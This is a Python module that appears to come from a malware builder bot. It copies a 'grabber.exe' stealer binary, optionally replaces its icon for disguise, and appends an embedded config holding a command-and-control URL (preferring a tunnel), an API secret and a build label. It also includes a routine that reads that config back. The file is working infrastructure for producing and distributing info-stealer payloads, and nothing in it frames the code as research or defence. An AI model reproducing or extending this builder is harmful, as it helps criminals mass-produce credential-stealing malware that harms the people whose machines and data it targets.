from __future__ import annotations

import json
import secrets
import struct
import time
from pathlib import Path

from bot.config import Settings
from bot.services.icon import ICON_SUPPORTED, IconError, apply_icon

MAGIC = b"OLLCFG1\x00"


class BuildError(RuntimeError):
    pass


def new_build_id() -> str:
    return f"{int(time.time()):x}{secrets.token_hex(3)}"


def human_size(size: int) -> str:
    for unit in ("Б", "КБ", "МБ", "ГБ"):
        if size < 1024 or unit == "ГБ":
            return f"{size:.0f} {unit}" if unit == "Б" else f"{size:.1f} {unit}"
        size /= 1024.0
    return f"{size:.1f} ГБ"


def payload_config(settings: Settings, build_id: str, label: str) -> dict[str, str]:
    # A tunnel started from inside the bot (/tunnel) outranks the static URL:
    # on a host without an inbound port it is the only reachable address.
    from bot.services import tunnel

    return {
        "c2": tunnel.current_url() or settings.c2_public_url,
        "api": settings.api_secret,
        "build": build_id,
        "label": label,
    }


def build_executable(
    settings: Settings,
    build_id: str,
    label: str,
    output: Path | None = None,
    icon_ico: bytes | None = None,
) -> Path:
    source = settings.grabber_exe
    if not source.exists():
        raise BuildError(f"grabber.exe not found: {source}")

    image = source.read_bytes()
    if image.endswith(MAGIC):
        raise BuildError("source executable already carries an embedded config")

    config = payload_config(settings, build_id, label)
    blob = json.dumps(config, ensure_ascii=False).encode("utf-8")

    target = output or (settings.builds_dir / f"{build_id}.exe")
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_bytes(image)

    # Resources are rewritten in place, so the icon lands before the config tail is glued on.
    # A Linux host has no resource API: the build ships with the default icon.
    if icon_ico and not ICON_SUPPORTED:
        icon_ico = None
    if icon_ico:
        try:
            apply_icon(target, icon_ico)
        except IconError as exc:
            target.unlink(missing_ok=True)
            raise BuildError(str(exc)) from exc

    with target.open("ab") as handle:
        handle.write(blob)
        handle.write(struct.pack("<I", len(blob)))
        handle.write(MAGIC)
    return target


def read_config(exe_path: Path) -> dict[str, str]:
    data = exe_path.read_bytes()
    if not data.endswith(MAGIC) or len(data) < 12:
        return {}
    (length,) = struct.unpack("<I", data[-12:-8])
    if length == 0 or length > len(data) - 12:
        return {}
    raw = data[-12 - length : -12]
    try:
        parsed = json.loads(raw.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return {}
    return {str(k): str(v) for k, v in parsed.items()}
